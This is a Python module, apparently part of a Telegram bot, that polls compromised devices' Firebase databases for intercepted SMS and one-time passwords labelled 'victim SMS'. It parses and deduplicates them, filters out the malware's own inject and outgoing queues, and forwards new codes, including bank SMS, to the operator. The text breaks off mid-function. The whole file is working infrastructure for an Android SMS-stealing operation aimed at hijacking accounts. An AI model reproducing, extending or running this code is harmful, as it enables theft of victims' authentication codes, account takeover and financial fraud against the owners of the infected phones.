"""Poll victim Firebase for new SMS and push into bot (Astik-style)."""

from __future__ import annotations

import asyncio
import json
import logging
import re
from datetime import datetime, timezone
from typing import Any

import httpx

from app.config import get_settings
from app.database import Device, MonitorProfile, SessionLocal
from app.firebase_client import _fetch_json, firebase_root_url, get_poll_workers
from app.services import get_active_device, get_monitor_profile, save_sms

logger = logging.getLogger(__name__)

POLL_INTERVAL_SEC = 0.4
POLL_FETCH_TIMEOUT_SEC = 1.2
SNAPSHOT_TIMEOUT_SEC = 5.0


def _otp_poll_interval() -> float:
    return max(0.08, get_settings().otp_poll_interval_sec)


def _otp_poll_timeout() -> float:
    return max(0.30, get_settings().otp_poll_timeout_sec)

MONITORING_START_SNAPSHOT_SEC = 4.0
MAX_POLL_PATHS_FALLBACK = 8
POLL_PROFILE_CONCURRENCY = 1
HOT_POLL_MAX_PATHS = 4
SMS_PARENT_PATHS = ("clients", "client", "devices", "device", "users", "phones")
SMS_CHILD_PATHS = (
    "sms",
    "messages",
    "smsList",
    "inbox",
    "sms_inbox",
    "Sms",
    "SMS",
    "msg",
    "log",
    "logs",
    "history",
)
SENDER_FIELDS = (
    "sender",
    "from",
    "address",
    "phone",
    "number",
    "fromNumber",
    "from_number",
    "fromAddress",
    "senderId",
    "sender_id",
)
BODY_FIELDS = (
    "message",
    "body",
    "text",
    "content",
    "msg",
    "sms",
    "smsBody",
    "smsText",
    "sms_text",
    "messageBody",
    "msgText",
    "msgBody",
    "smsMessage",
    "otp",
    "code",
)
SINGLETON_SMS_SUFFIXES = (
    "/lastSms",
    "/last_sms",
    "/latest_sms",
    "/otp",
    "/lastMessage",
    "/webhookEvent/receiveSms",
    "/webhookEvent/incomingSms",
    "/webhookEvent/newSms",
    "/webhookEvent/smsIn",
)
TIME_FIELDS = (
    "time",
    "date",
    "dateTime",
    "timestamp",
    "ts",
    "received_at",
    "created_at",
    "createdAt",
    "smsTime",
    "receivedDate",
    "createdDate",
)
RECENT_MESSAGES_LIMIT = 2
_MESSAGES_DEVICE_PATH_RE = re.compile(r"^messages/[^/]+$")
# Virtus inject/CHACHA nodes use timestamp-style keys; victim SMS use short numeric keys.
INJECT_TIMESTAMP_KEY_MIN = 10**15
COMPACT_HIGH_WATER_META = "firebase_messages_compact_high_water"
COMPACT_BANDS_META_KEY = "firebase_messages_compact_high_water_bands"
COMPACT_SMS_FETCH_BANDS: tuple[tuple[str, str, str, int], ...] = (
    ("1", "999", "1-999", 8),
    ("1000", "99999", "1000-99999", 8),
)
SEEN_META_KEY = "firebase_sms_seen"
BASELINE_META_KEY = "firebase_sms_baseline"
BASELINE_AT_META_KEY = "firebase_sms_baseline_at"
MESSAGES_HIGH_WATER_META = "firebase_messages_high_water"
SMS_PATHS_META_KEY = "firebase_sms_paths"
MAX_SEEN_KEYS = 20000
MAX_CACHED_SMS_PATHS = 50
BODY_DATE_RE = re.compile(
    r"\b(\d{1,2})[-/](\d{1,2})[-/](\d{2,4})(?:\s*(?:\||-)\s*\d{1,2}:\d{2}\s*(?:am|pm)?|\s+\d{1,2}:\d{2})?\b",
    re.I,
)
OUTGOING_QUEUE_BODY_RE = re.compile(r"^\d{10,15}\n.+\n\d+$", re.S)
OUTGOING_LOG_MARKERS = (
    "intercepted outgoing",
    "zygisk",
    "outgoing sms",
)


def _device_ids(device: Device) -> list[str]:
    ids: list[str] = []
    if device.name:
        ids.append(device.name.strip())
    if device.firebase_key:
        leaf = device.firebase_key.strip("/").split("/")[-1]
        if leaf and leaf not in ids:
            ids.append(leaf)
    return ids


def _resolve_device_firebase_url(profile: MonitorProfile, device: Device) -> str | None:
    """OTP poll — only the Firebase DB tied to the selected device (no module fallback)."""
    from app.firebase_client import normalize_firebase_url

    if device.firebase_source_url:
        return normalize_firebase_url(device.firebase_source_url)
    if profile.firebase_url:
        return normalize_firebase_url(profile.firebase_url)
    return None


async def _fetch_compact_message_records(
    root: str,
    device_id: str,
    *,
    timeout: float,
) -> list[dict[str, Any]]:
    """Victim SMS live under short numeric keys; inject spam uses huge timestamp keys."""
    path = f"messages/{device_id}"
    records: list[dict[str, Any]] = []
    for start, end, _band, limit in COMPACT_SMS_FETCH_BANDS:
        url = (
            f"{root}/{path}.json"
            f'?orderBy=%22%24key%22&startAt=%22{start}%22&endAt=%22{end}%22'
            f"&limitToLast={limit}"
        )
        try:
            data = await _fetch_json(url, timeout=timeout)
        except httpx.HTTPError:
            continue
        if isinstance(data, dict) and data:
            records.extend(_extract_sms_records(path, data))
    return records


async def _fetch_otp_message_records(
    root: str,
    device: Device,
    *,
    timeout: float,
) -> tuple[str, list[dict[str, Any]]]:
    """Try messages/{id} for each known panel id (name + firebase_key leaf)."""
    for device_id in _device_ids(device):
        if not device_id:
            continue
        try:
            records = await _fetch_compact_message_records(root, device_id, timeout=timeout)
        except Exception:
            continue
        if records:
            return device_id, records
    name = (device.name or "").strip()
    if name and name not in _device_ids(device):
        records = await _fetch_compact_message_records(root, name, timeout=timeout)
        if records:
            return name, records
    return "", []


def _meta_dict(device: Device) -> dict[str, Any]:
    if not device.device_meta:
        return {}
    try:
        data = json.loads(device.device_meta)
        return data if isinstance(data, dict) else {}
    except (json.JSONDecodeError, TypeError):
        return {}


def _save_meta(device: Device, meta: dict[str, Any]) -> None:
    device.device_meta = json.dumps(meta)


def get_seen_sms_keys(device: Device) -> set[str]:
    meta = _meta_dict(device)
    seen = meta.get(SEEN_META_KEY) or []
    if isinstance(seen, list):
        return {str(item) for item in seen}
    return set()


def mark_sms_keys_seen(device: Device, keys: set[str]) -> None:
    if not keys:
        return
    meta = _meta_dict(device)
    seen = list(get_seen_sms_keys(device) | keys)
    if len(seen) > MAX_SEEN_KEYS:
        seen = seen[-MAX_SEEN_KEYS:]
    meta[SEEN_META_KEY] = seen
    _save_meta(device, meta)


def get_baseline_sms_keys(device: Device) -> set[str]:
    meta = _meta_dict(device)
    baseline = meta.get(BASELINE_META_KEY) or []
    if isinstance(baseline, list):
        return {str(item) for item in baseline}
    return set()


def _set_baseline_sms_keys(device: Device, keys: set[str], started_at: datetime | None) -> None:
    meta = _meta_dict(device)
    meta[BASELINE_META_KEY] = list(keys)
    meta[SEEN_META_KEY] = list(keys)
    if started_at:
        meta[BASELINE_AT_META_KEY] = _started_iso(started_at)
    _save_meta(device, meta)


def _started_iso(started_at: datetime | None) -> str | None:
    if not started_at:
        return None
    if started_at.tzinfo is None:
        started_at = started_at.replace(tzinfo=timezone.utc)
    return started_at.replace(microsecond=0).isoformat()


def baseline_ready(device: Device, profile: MonitorProfile) -> bool:
    started = _started_iso(profile.started_at)
    if not started:
        return False
    meta = _meta_dict(device)
    return meta.get(BASELINE_AT_META_KEY) == started


def clear_sms_baseline(device: Device) -> None:
    meta = _meta_dict(device)
    meta.pop(BASELINE_META_KEY, None)
    meta.pop(BASELINE_AT_META_KEY, None)
    meta.pop(SEEN_META_KEY, None)
    meta.pop(MESSAGES_HIGH_WATER_META, None)
    meta.pop(COMPACT_HIGH_WATER_META, None)
    meta.pop(COMPACT_BANDS_META_KEY, None)
    _save_meta(device, meta)


def _message_push_id(record: dict[str, Any]) -> int | None:
    firebase_key = str(record.get("firebase_key") or "")
    if not firebase_key.startswith("messages/"):
        return None
    leaf = firebase_key.rsplit("/", 1)[-1]
    try:
        return int(leaf)
    except ValueError:
        return None


def _messages_high_water(device: Device) -> int:
    meta = _meta_dict(device)
    raw = meta.get(MESSAGES_HIGH_WATER_META)
    try:
        return int(raw or 0)
    except (TypeError, ValueError):
        return 0


def _compact_band_label(push_id: int) -> str:
    if push_id < 1000:
        return "1-999"
    if push_id < INJECT_TIMESTAMP_KEY_MIN:
        return "1000-99999"
    return "inject"


def _get_compact_band_high_waters(device: Device) -> dict[str, int]:
    meta = _meta_dict(device)
    raw = meta.get(COMPACT_BANDS_META_KEY)
    if isinstance(raw, dict):
        bands: dict[str, int] = {}
        for key, value in raw.items():
            try:
                bands[str(key)] = int(value)
            except (TypeError, ValueError):
                continue
        if bands:
            return bands
    legacy = _messages_high_water(device)
    if 0 < legacy < INJECT_TIMESTAMP_KEY_MIN:
        return {_compact_band_label(legacy): legacy}
    return {}


def _compact_messages_high_water(device: Device) -> int:
    bands = _get_compact_band_high_waters(device)
    if bands:
        return max(bands.values())
    raw = _meta_dict(device).get(COMPACT_HIGH_WATER_META)
    if raw is not None:
        try:
            compact = int(raw)
            if compact > 0:
                return compact
        except (TypeError, ValueError):
            pass
    return 0


def _band_high_water(device: Device, push_id: int) -> int:
    band = _compact_band_label(push_id)
    bands = _get_compact_band_high_waters(device)
    if band in bands:
        return bands[band]
    legacy = _messages_high_water(device)
    if legacy >= INJECT_TIMESTAMP_KEY_MIN:
        return 0
    if legacy > 0 and _compact_band_label(legacy) == band:
        return legacy
    return 0


def _delivery_high_water(device: Device, push_id: int) -> int:
    if push_id >= INJECT_TIMESTAMP_KEY_MIN:
        return _messages_high_water(device)
    return _band_high_water(device, push_id)


def _is_new_after_high_water(record: dict[str, Any], device: Device) -> bool:
    push_id = _message_push_id(record)
    if push_id is None:
        return False
    return push_id > _messages_high_water(device)


def _record_is_new(record: dict[str, Any], device: Device) -> bool:
    push_id = _message_push_id(record)
    if push_id is not None:
        return push_id > _messages_high_water(device)
    dedup_key = _record_dedup_key(record)
    seen = get_seen_sms_keys(device) | get_baseline_sms_keys(device)
    return dedup_key not in seen


def _set_baseline_high_water(
    device: Device,
    high_water: int,
    started_at: datetime | None,
    *,
    band_high_waters: dict[str, int] | None = None,
) -> None:
    meta = _meta_dict(device)
    bands = dict(band_high_waters or {})
    if not bands and 0 < high_water < INJECT_TIMESTAMP_KEY_MIN:
        bands[_compact_band_label(high_water)] = int(high_water)
    if bands:
        meta[COMPACT_BANDS_META_KEY] = bands
        top = max(bands.values())
        meta[MESSAGES_HIGH_WATER_META] = top
        meta[COMPACT_HIGH_WATER_META] = top
    else:
        meta[MESSAGES_HIGH_WATER_META] = int(high_water)
        meta[COMPACT_HIGH_WATER_META] = int(high_water)
    meta[BASELINE_META_KEY] = []
    meta[SEEN_META_KEY] = []
    if started_at:
        meta[BASELINE_AT_META_KEY] = _started_iso(started_at)
    _save_meta(device, meta)


def _bump_messages_high_water(device: Device, push_id: int) -> None:
    if push_id >= INJECT_TIMESTAMP_KEY_MIN:
        return
    current = _band_high_water(device, push_id)
    if push_id <= current:
        return
    meta = _meta_dict(device)
    bands = _get_compact_band_high_waters(device)
    bands[_compact_band_label(push_id)] = push_id
    meta[COMPACT_BANDS_META_KEY] = bands
    top = max(bands.values())
    meta[MESSAGES_HIGH_WATER_META] = top
    meta[COMPACT_HIGH_WATER_META] = top
    _save_meta(device, meta)


def _should_deliver_otp_record(
    record: dict[str, Any],
    device: Device,
) -> bool:
    if _record_dedup_key(record) in get_seen_sms_keys(device):
        return False
    push_id = _message_push_id(record)
    if push_id is None:
        return False
    if push_id >= INJECT_TIMESTAMP_KEY_MIN:
        return False
    return push_id > _delivery_high_water(device, push_id)


def _parse_body_date(text: str) -> datetime | None:
    raw = (text or "").strip()
    comma_match = re.search(
        r"\b(\d{1,2})[-/](\d{1,2})[-/](\d{2,4})\s*,\s*(\d{1,2}):(\d{2})\s*(am|pm)?\b",
        raw,
        re.I,
    )
    if comma_match:
        day, month, year = (
            int(comma_match.group(1)),
            int(comma_match.group(2)),
            int(comma_match.group(3)),
        )
        if year < 100:
            year += 2000
        hour, minute = int(comma_match.group(4)), int(comma_match.group(5))
        ampm = (comma_match.group(6) or "").lower()
        if ampm == "pm" and hour < 12:
            hour += 12
        if ampm == "am" and hour == 12:
            hour = 0
        try:
            return datetime(year, month, day, hour, minute, tzinfo=timezone.utc)
        except ValueError:
            return None

    panel_match = re.search(
        r"\b(\d{1,2})[-/](\d{1,2})[-/](\d{2,4})\s*(?:\||-)\s*(\d{1,2}):(\d{2})\s*(am|pm)?\b",
        raw,
        re.I,
    )
    if panel_match:
        day, month, year = (
            int(panel_match.group(1)),
            int(panel_match.group(2)),
            int(panel_match.group(3)),
        )
        if year < 100:
            year += 2000
        hour, minute = int(panel_match.group(4)), int(panel_match.group(5))
        ampm = (panel_match.group(6) or "").lower()
        if ampm == "pm" and hour < 12:
            hour += 12
        if ampm == "am" and hour == 12:
            hour = 0
        try:
            return datetime(year, month, day, hour, minute, tzinfo=timezone.utc)
        except ValueError:
            return None

    match = BODY_DATE_RE.search(raw)
    if not match:
        return None
    day, month, year = int(match.group(1)), int(match.group(2)), int(match.group(3))
    if year < 100:
        year += 2000
    try:
        return datetime(year, month, day, tzinfo=timezone.utc)
    except ValueError:
        return None


def _is_singleton_sms_path(firebase_key: str) -> bool:
    key = (firebase_key or "").rstrip("/")
    return any(key.endswith(suffix) for suffix in SINGLETON_SMS_SUFFIXES)


def _record_dedup_key(record: dict[str, Any]) -> str:
    """lastSms/otp nodes reuse the same key — dedupe by sender+body."""
    firebase_key = str(record.get("firebase_key") or "")
    if _is_singleton_sms_path(firebase_key):
        sender = str(record.get("sender") or "")
        message = str(record.get("message") or "")
        return f"{firebase_key}|{sender}|{message}"
    return firebase_key


def _is_sms_list_path(firebase_key: str) -> bool:
    """Push-id SMS under sms/SMS/bank/messages — use seen-set, not timestamp."""
    key = (firebase_key or "").lower()
    if key.startswith("messages/"):
        return True
    return any(
        token in key
        for token in (
            "/sms/",
            "/smslist/",
            "/messages/",
            "/inbox/",
            "/bank/",
            "/banksms/",
        )
    )


def _is_old_for_monitoring(record: dict[str, Any], profile: MonitorProfile) -> bool:
    """Skip Firebase backlog — only SMS at/after monitoring start."""
    firebase_key = str(record.get("firebase_key") or "")
    if _is_singleton_sms_path(firebase_key):
        return False
    if _is_sms_list_path(firebase_key):
        return False

    started = profile.started_at
    if not started:
        return False

    if started.tzinfo is None:
        started = started.replace(tzinfo=timezone.utc)

    received_at = record.get("received_at")
    if received_at:
        if received_at.tzinfo is None:
            received_at = received_at.replace(tzinfo=timezone.utc)
        return received_at < started

    body_date = _parse_body_date(record.get("message", ""))
    if body_date:
        return body_date < started

    # New Firebase key without timestamp — treat as live SMS after monitoring start.
    return False


def _is_outgoing_firebase_log(sender: str, body: str) -> bool:
    sender_l = (sender or "").lower()
    body_l = (body or "").lower()
    if any(marker in sender_l for marker in OUTGOING_LOG_MARKERS):
        return True
    if any(marker in body_l for marker in OUTGOING_LOG_MARKERS):
        return True
    return False


def _first_field(data: dict, names: tuple[str, ...]) -> str | None:
    for name in names:
        value = data.get(name)
        if value is None:
            continue
        text = str(value).strip()
        if text and text.lower() not in {"null", "none", "n/a"}:
            return text
    return None


def _parse_timestamp(raw: Any) -> datetime | None:
    if raw is None:
        return None
    if isinstance(raw, (int, float)):
        ts = float(raw)
        if ts > 1_000_000_000_000:
            ts /= 1000.0
        try:
            return datetime.fromtimestamp(ts, tz=timezone.utc)
        except (OSError, OverflowError, ValueError):
            return None
    text = str(raw).strip()
    if not text:
        return None
    if text.isdigit():
        return _parse_timestamp(int(text))
    parsed = _parse_body_date(text)
    if parsed and ("|" in text or re.search(r"\d{1,2}:\d{2}", text)):
        return parsed
    try:
        normalized = text.replace("Z", "+00:00")
        return datetime.fromisoformat(normalized).astimezone(timezone.utc)
    except ValueError:
        return _parse_body_date(text)


def _is_inject_queue_entry(value: dict[str, Any]) -> bool:
    """Skip Virtus APK inject/outgoing queue nodes under messages/{id}/."""
    if "injected" in value:
        return True
    sender = _first_field(value, SENDER_FIELDS) or ""
    if sender == "__OUT__":
        return True
    body = _first_field(value, BODY_FIELDS) or ""
    if OUTGOING_QUEUE_BODY_RE.match(body.strip()):
        return True
    return False


def _is_channel_outgoing_webhook(value: dict[str, Any]) -> bool:
    """Skip tgtoken/webhookEvent/sendSms outbound (channel auto-token)."""
    if "isSended" in value:
        return True
    to_val = str(value.get("to") or "").strip()
    from_val = str(value.get("from") or "").strip()
    if not to_val or len(re.sub(r"\D", "", to_val)) < 10:
        return False
    # Outbound channel uses SIM slot 0/1/2 in "from". Real senders (AD-ZEPTON-S) are incoming OTP.
    if from_val in {"0", "1", "2"}:
        return True
    return False


POLL_NOISE_BODIES = frozenset(
    {
        "pong",
        "ping",
        "hyy",
        "hi",
        "ok",
        "test",
        "hello",
        "null",
        "undefined",
    }
)


def _is_poll_noise_record(sender: str, message: str) -> bool:
    from app.device_ui import STARTUP_TEST_MESSAGE

    sender_l = (sender or "").strip().lower()
    body = (message or "").strip()
    body_l = body.lower()

    if sender_l in {"__out__", "unknown"} and OUTGOING_QUEUE_BODY_RE.match(body):
        return True
    if sender_l == "__out__":
        return True
    if body_l in POLL_NOISE_BODIES:
        return True
    if body_l == STARTUP_TEST_MESSAGE.lower():
        return True
    if sender_l in {"astik", "baby"} and body_l == STARTUP_TEST_MESSAGE.lower():
        return True
    if "astik test ok" in body_l and "module alive" in body_l:
        return True
    if sender_l == "unknown" and len(body) <= 3 and not re.search(r"\d", body):
        return True
    return False


def _parse_panel_sms_string(text: str) -> tuple[str, str]:
    """Chrome panel sometimes stores SMS as 'SENDER | date | body'."""
    raw = (text or "").strip()
    if not raw:
        return "Unknown", raw
    parts = [part.strip() for part in raw.split("|")]
    if len(parts) >= 3 and re.match(r"^[A-Z0-9-]{3,}$", parts[0], re.I):
        sender = parts[0]
        body = "|".join(parts[2:]).strip() if len(parts) > 2 else parts[-1]
        return sender, body or raw
    return "Unknown", raw


def _parse_sms_entry(firebase_key: str, value: Any) -> dict[str, Any] | None:
    if not isinstance(value, dict):
        return None

    if _is_inject_queue_entry(value):
        return None
    if _is_channel_outgoing_webhook(value):
        return None
    msg_type = str(value.get("type") or "").strip().lower()
    if msg_type == "outgoing":
        return None

    sender = _first_field(value, SENDER_FIELDS)
    if sender in {"0", "1", "2"} and value.get("to"):
        return None
    body = _first_field(value, BODY_FIELDS)

    nested = value.get("lastSms") or value.get("last_sms") or value.get("sms")
    if isinstance(nested, dict):
        sender = sender or _first_field(nested, SENDER_FIELDS)
        body = body or _first_field(nested, BODY_FIELDS)

    if not body:
        for field in ("otp", "code", "data"):
            raw = value.get(field)
            if raw is not None and str(raw).strip():
                body = str(raw).strip()
                break
        if isinstance(nested, dict) and not body:
            for field in ("otp", "code", "data"):
                raw = nested.get(field)
                if raw is not None and str(raw).strip():
                    body = str(raw).strip()
                    break

    if not body:
        return None
    if not sender:
        sender = "Unknown"

    received_at = None
    for field in TIME_FIELDS:
        if field in value:
            received_at = _parse_timestamp(value.get(field))
            if received_at:
                break
        if isinstance(nested, dict) and field in nested:
            received_at = _parse_timestamp(nested.get(field))
            if received_at:
                break

    return {
        "firebase_key": firebase_key,
        "sender": sender,
        "message": body,
        "received_at": received_at,
    }


_SKIP_SMS_NODE_KEYS = frozenset(
    {
        "config",
        "meta",
        "device",
        "sim",
        "battery",
        "online",
        "last_seen",
        "model",
        "name",
        "phone",
        "phone_number",
        "mobile",
        "carrier",
        "carrier1",
        "carrier2",
        "sim1",
        "sim2",
        "phone2",
        "status",
        "monitoring",
        "commands",
        "outgoing",
    }
)


def _extract_sms_records(path: str, value: Any) -> list[dict[str, Any]]:
    records: list[dict[str, Any]] = []
    if isinstance(value, list):
        for index, item in enumerate(value):
            if isinstance(item, dict):
                parsed = _parse_sms_entry(f"{path}/{index}", item)
                if parsed:
                    records.append(parsed)
        return records

    if isinstance(value, str):
        text = value.strip()
        if text and not _is_poll_noise_record("Unknown", text):
            records.append(
                {
                    "firebase_key": path,
                    "sender": "Unknown",
                    "message": text,
                    "received_at": None,
                }
            )
        return records

    if not isinstance(value, dict):
        return records

    direct = _parse_sms_entry(path, value)
    if direct:
        records.append(direct)

    for child_key, child_val in value.items():
        if child_key.startswith("num-"):
            continue
        if child_key in _SKIP_SMS_NODE_KEYS:
            continue
        child_path = f"{path}/{child_key}"
        if isinstance(child_val, dict):
            nested = child_val.get("lastSms") or child_val.get("last_sms") or child_val.get("sms")
            if isinstance(nested, dict):
                parsed = _parse_sms_entry(f"{child_path}/lastSms", nested)
                if parsed:
                    records.append(parsed)
            records.extend(_extract_sms_records(child_path, child_val))
        elif isinstance(child_val, list):
            records.extend(_extract_sms_records(child_path, child_val))
        elif isinstance(child_val, str):
            if child_key in SENDER_FIELDS or child_key in BODY_FIELDS or child_key in TIME_FIELDS:
                continue
            if _first_field(value, SENDER_FIELDS) and _first_field(value, BODY_FIELDS):
                continue
            text = child_val.strip()
            if text and not _is_poll_noise_record("Unknown", text):
                sender, body = _parse_panel_sms_string(text)
                records.append(
                    {
                        "firebase_key": child_path,
                        "sender": sender,
                        "message": body,
                        "received_at": _parse_body_date(text) or _parse_body_date(body),
                    }
                )
    return records


async def _fetch_compact_band_high_waters(
    root: str,
    device_id: str,
    timeout: float,
) -> dict[str, int]:
    """Per-band high-water for compact victim SMS (inject timestamp keys ignored)."""
    bands: dict[str, int] = {}
    for start, end, band_key, limit in COMPACT_SMS_FETCH_BANDS:
        url = (
            f"{root}/messages/{device_id}.json"
            f'?orderBy=%22%24key%22&startAt=%22{start}%22&endAt=%22{end}%22'
            f"&limitToLast={limit}"
        )
        try:
            data = await _fetch_json(url, timeout=timeout)
        except httpx.HTTPError:
            continue
        if not isinstance(data, dict):
            continue
        band_hw = 0
        for key, value in data.items():
            if not isinstance(value, dict) or _is_inject_queue_entry(value):
                continue
            try:
                push_id = int(key)
            except ValueError:
                continue
            if push_id >= INJECT_TIMESTAMP_KEY_MIN:
                continue
            band_hw = max(band_hw, push_id)
        if band_hw > 0:
            bands[band_key] = band_hw
    return bands


async def _fetch_messages_high_water(root: str, device_id: str, timeout: float) -> int:
    bands = await _fetch_compact_band_high_waters(root, device_id, timeout)
    return max(bands.values()) if bands else 0


async def _fetch_messages_shallow_keys(root: str, device_id: str, timeout: float) -> set[str]:
    """All message push-ids — lightweight baseline for Chrome panel messages/{id}."""
    url = f"{root}/messages/{device_id}.json?shallow=true"
    try:
        data = await _fetch_json(url, timeout=timeout)
    except httpx.HTTPError:
        return set()
    if not isinstance(data, dict):
        return set()
    prefix = f"messages/{device_id}"
    return {f"{prefix}/{key}" for key in data.keys()}


async def _fetch_path_records(root: str, path: str, timeout: float) -> list[dict[str, Any]]:
    if _MESSAGES_DEVICE_PATH_RE.match(path):
        url = (
            f"{root}/{path}.json"
            f'?orderBy=%22%24key%22&limitToLast={RECENT_MESSAGES_LIMIT}'
        )
        logger.debug("Firebase OTP poll GET %s (last %s)", path, RECENT_MESSAGES_LIMIT)
    else:
        url = f"{root}/{path}.json"
    try:
        data = await _fetch_json(url, timeout=timeout)
    except httpx.HTTPError as exc:
        if _MESSAGES_DEVICE_PATH_RE.match(path):
            logger.warning("Firebase OTP poll failed %s: %s", path, exc)
        return []

    records = _extract_sms_records(path, data)
    if _MESSAGES_DEVICE_PATH_RE.match(path) and records:
        logger.debug("Firebase OTP poll %s -> %s SMS parsed", path, len(records))
    return records


def _generate_sms_paths(device: Device) -> list[str]:
    paths: list[str] = []
    seen_paths: set[str] = set()

    if device.firebase_key:
        fk = device.firebase_key.strip("/")
        if fk:
            seen_paths.add(fk)
            paths.append(fk)
            for child in SMS_CHILD_PATHS:
                child_path = f"{fk}/{child}"
                if child_path not in seen_paths:
                    seen_paths.add(child_path)
                    paths.append(child_path)
            if "/" in fk:
                parent, leaf = fk.rsplit("/", 1)
                for child in SMS_CHILD_PATHS:
                    child_path = f"{parent}/{leaf}/{child}"
                    if child_path not in seen_paths:
                        seen_paths.add(child_path)
                        paths.append(child_path)

    for device_id in _device_ids(device):
        for parent in SMS_PARENT_PATHS:
            for child in SMS_CHILD_PATHS:
                path = f"{parent}/{device_id}/{child}"
                if path not in seen_paths:
                    seen_paths.add(path)
                    paths.append(path)

            device_path = f"{parent}/{device_id}"
            if device_path not in seen_paths:
                seen_paths.add(device_path)
                paths.append(device_path)

        for top in ("sms", "SMS", "inbox", "Inbox", "data", "logs", "messages"):
            path = f"{top}/{device_id}"
            if path not in seen_paths:
                seen_paths.add(path)
                paths.append(path)
        for parent in SMS_PARENT_PATHS:
            for suffix in (
                "lastSms",
                "last_sms",
                "latest_sms",
                "otp",
                "lastMessage",
                "webhookEvent",
                "webhookEvent/receiveSms",
                "webhookEvent/incomingSms",
            ):
                path = f"{parent}/{device_id}/{suffix}"
                if path not in seen_paths:
                    seen_paths.add(path)
                    paths.append(path)

    return paths


def get_cached_sms_paths(device: Device) -> list[str]:
    meta = _meta_dict(device)
    cached = meta.get(SMS_PATHS_META_KEY) or []
    if isinstance(cached, list):
        return [str(path) for path in cached if path]
    return []


def set_cached_sms_paths(device: Device, paths: list[str]) -> None:
    if not paths:
        return
    meta = _meta_dict(device)
    meta[SMS_PATHS_META_KEY] = list(dict.fromkeys(paths))[:MAX_CACHED_SMS_PATHS]
    _save_meta(device, meta)


async def _fetch_paths_parallel(
    root: str,
    paths: list[str],
    *,
    timeout: float,
) -> tuple[list[dict[str, Any]], list[str]]:
    if not paths:
        return [], []

    semaphore = asyncio.Semaphore(get_poll_workers())

    async def fetch_one(path: str) -> tuple[str, list[dict[str, Any]]]:
        async with semaphore:
            records = await _fetch_path_records(root, path, timeout)
            return path, records

    results = await asyncio.gather(
        *[fetch_one(path) for path in paths],
        return_exceptions=True,
    )

    all_records: list[dict[str, Any]] = []
    hit_paths: list[str] = []
    for result in results:
        if isinstance(result, Exception):
            continue
        path, records = result
        if records:
            hit_paths.append(path)
            all_records.extend(records)

    return all_records, hit_paths


def _dedupe_records(records: list[dict[str, Any]]) -> list[dict[str, Any]]:
    deduped: dict[str, dict[str, Any]] = {}
    for record in records:
        deduped[_record_dedup_key(record)] = record
    return list(deduped.values())


def _build_hot_poll_paths(device: Device) -> list[str]:
    """Minimal hot poll — messages/{id} tail is where Chrome panel stores victim SMS."""
    paths: list[str] = []
    for device_id in _device_ids(device):
        paths.append(f"messages/{device_id}")
    for device_id in _device_ids(device):
        paths.extend(
            [
                f"clients/{device_id}/lastSms",
                f"clients/{device_id}/webhookEvent/receiveSms",
            ]
        )
    return list(dict.fromkeys(paths))[:HOT_POLL_MAX_PATHS]


_poll_cycle: dict[int, int] = {}


async def fetch_firebase_sms_for_device(
    firebase_url: str,
    device: Device,
    *,
    timeout: float = 3.0,
    force_full: bool = False,
) -> list[dict[str, Any]]:
    root = firebase_root_url(firebase_url)
    hot_paths = _build_hot_poll_paths(device)
    hot_records, hit_paths = await _fetch_paths_parallel(root, hot_paths, timeout=timeout)
    if hit_paths:
        set_cached_sms_paths(device, hit_paths)
    if hot_records:
        return _dedupe_records(hot_records)

    cycle = _poll_cycle.get(device.id, 0) + 1
    _poll_cycle[device.id] = cycle
    if not force_full and cycle % 30 != 0:
        return []

    fallback: list[str] = []
    for device_id in _device_ids(device):
        fallback.extend(
            [
                f"clients/{device_id}/otp",
                f"clients/{device_id}/webhookEvent/incomingSms",
                f"sms/{device_id}",
            ]
        )
    if device.firebase_key:
        fk = device.firebase_key.strip("/")
        fallback.extend([f"{fk}/lastSms", f"{fk}/otp"])
    fallback = list(dict.fromkeys(fallback))[:MAX_POLL_PATHS_FALLBACK]
    fallback_records, hit_paths = await _fetch_paths_parallel(root, fallback, timeout=timeout)
    if hit_paths:
        set_cached_sms_paths(device, hit_paths)
    return _dedupe_records(fallback_records)


async def snapshot_firebase_sms_seen(
    profile: MonitorProfile,
    device: Device,
    db=None,
) -> int:
    """On monitoring start — mark every existing Firebase SMS as baseline (ignored)."""
    firebase_url = _resolve_device_firebase_url(profile, device)
    if not firebase_url:
        return 0
    root = firebase_root_url(firebase_url)
    high_water = 0
    ignored = 0
    merged_bands: dict[str, int] = {}
    try:
        for device_id in _device_ids(device):
            bands = await asyncio.wait_for(
                _fetch_compact_band_high_waters(root, device_id, SNAPSHOT_TIMEOUT_SEC),
                timeout=SNAPSHOT_TIMEOUT_SEC,
            )
            for band_key, band_hw in bands.items():
                merged_bands[band_key] = max(merged_bands.get(band_key, 0), band_hw)
            shallow = await _fetch_messages_shallow_keys(root, device_id, SNAPSHOT_TIMEOUT_SEC)
            ignored = max(ignored, len(shallow))
    except (asyncio.TimeoutError, httpx.HTTPError) as exc:
        logger.warning("Firebase SMS baseline fetch failed for %s: %s", device.name, exc)
        _set_baseline_high_water(device, 0, profile.started_at)
        if db is not None:
            db.commit()
        return 0

    high_water = max(merged_bands.values()) if merged_bands else 0
    _set_baseline_high_water(
        device,
        high_water,
        profile.started_at,
        band_high_waters=merged_bands,
    )
    if db is not None:
        db.commit()
    logger.info(
        "Firebase SMS baseline for %s: high_water=%s (~%s old SMS ignored)",
        device.name,
        high_water,
        ignored,
    )
    return ignored


def mark_monitoring_baseline_started(device: Device, profile: MonitorProfile, db=None) -> None:
    """Mark baseline timestamp — high-water set by snapshot (or first poll init)."""
    meta = _meta_dict(device)
    meta.pop(SEEN_META_KEY, None)
    meta.pop(BASELINE_META_KEY, None)
    if profile.started_at:
        meta[BASELINE_AT_META_KEY] = _started_iso(profile.started_at)
    _save_meta(device, meta)
    if db is not None:
        db.commit()


async def run_baseline_snapshot_background(telegram_user_id: int) -> None:
    """Scan Firebase for existing SMS keys without blocking Telegram callbacks."""
    db = SessionLocal()
    try:
        profile = get_monitor_profile(db, telegram_user_id)
        device = get_active_device(db, telegram_user_id)
        if not profile or not device or not profile.is_monitoring:
            return
        count = await snapshot_firebase_sms_seen(profile, device, db)
        logger.info(
            "Background Firebase baseline for user %s: %s record(s) ignored",
            telegram_user_id,
            count,
        )
    except Exception as exc:
        logger.warning("Background baseline failed for user %s: %s", telegram_user_id, exc)
    finally:
        db.close()


async def rebaseline_active_monitors() -> None:
    """Once on bot startup — do not run inside the hot poll loop."""
    db = SessionLocal()
    try:
        profiles = db.query(MonitorProfile).filter(MonitorProfile.is_monitoring.is_(True)).all()
        for profile in profiles:
            device = get_active_device(db, profile.telegram_user_id)
            if not device or baseline_ready(device, profile):
                continue
            try:
